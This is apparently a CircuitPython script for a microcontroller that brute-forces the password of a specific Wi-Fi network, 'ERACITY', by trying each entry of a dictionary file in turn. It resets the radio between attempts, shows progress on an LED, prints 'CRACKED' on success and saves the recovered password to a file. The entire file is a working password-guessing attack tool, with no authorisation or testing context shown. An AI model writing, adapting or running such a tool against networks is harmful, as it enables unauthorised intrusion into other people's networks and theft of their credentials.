import wifi
import board
import digitalio
import time
import os

SSID = "ERACITY"
DICT_FILE = "/dictionary.txt"
FOUND_FILE = "/found.txt"

ATTEMPT_TIMEOUT = 12.0   # seconds per candidate
SETTLE = 0.4             # cool-down between attempts
MAX_TRIES = 500          # 0 = no limit; keeps a run under ~2 hours

led = digitalio.DigitalInOut(board.LED)
led.direction = digitalio.Direction.OUTPUT
led.value = False


def blink(times, delay=0.08):
    for _ in range(times):
        led.value = True
        time.sleep(delay)
        led.value = False
        time.sleep(delay)


def reset_radio():
    """Tear the station down so the next attempt starts clean."""
    try:
        wifi.radio.stop_station()
    except AttributeError:
        pass
    wifi.radio.enabled = False
    time.sleep(SETTLE)
    wifi.radio.enabled = True
    time.sleep(SETTLE)


def try_password(password):
    reset_radio()
    try:
        wifi.radio.connect(SSID, password, timeout=ATTEMPT_TIMEOUT)
        return True
    except Exception:
        return False


# --- preflight: is the target even audible? ---
print("Scanning...")
seen = {}
for net in wifi.radio.start_scanning_networks():
    seen[net.ssid] = (net.rssi, net.authmode)
wifi.radio.stop_scanning_networks()

if SSID not in seen:
    print("Target SSID not in scan. 2.4GHz-only radio, hidden AP, or out of range.")
    blink(20)
else:
    rssi, authmode = seen[SSID]
    print(f"Target found. RSSI {rssi} dBm, authmode {authmode}")

    with open(DICT_FILE) as f:
        passwords = [ln.strip() for ln in f if ln.strip()]

    if MAX_TRIES:
        passwords = passwords[:MAX_TRIES]

    total = len(passwords)
    print(f"{total} candidates queued.")

    found = None
    start = time.monotonic()

    for i, pw in enumerate(passwords, 1):
        elapsed = time.monotonic() - start
        print(f"[{i}/{total}] {pw}  ({elapsed:.0f}s)")
        led.value = True

        if try_password(pw):
            found = pw
            break

        led.value = False
        print("    no")

    if found:
        led.value = True
        print(f"\nCRACKED: {found}")
        print("IP:", wifi.radio.ipv4_address)
        try:
            with open(FOUND_FILE, "w") as f:
                f.write(f"{SSID}:{found}\n")
        except OSError as e:
            print("Could not write result (need remount):", e)
        blink(5, 0.2)
    else:
        led.value = False
        print("\nExhausted list. No match.")
        blink(15)
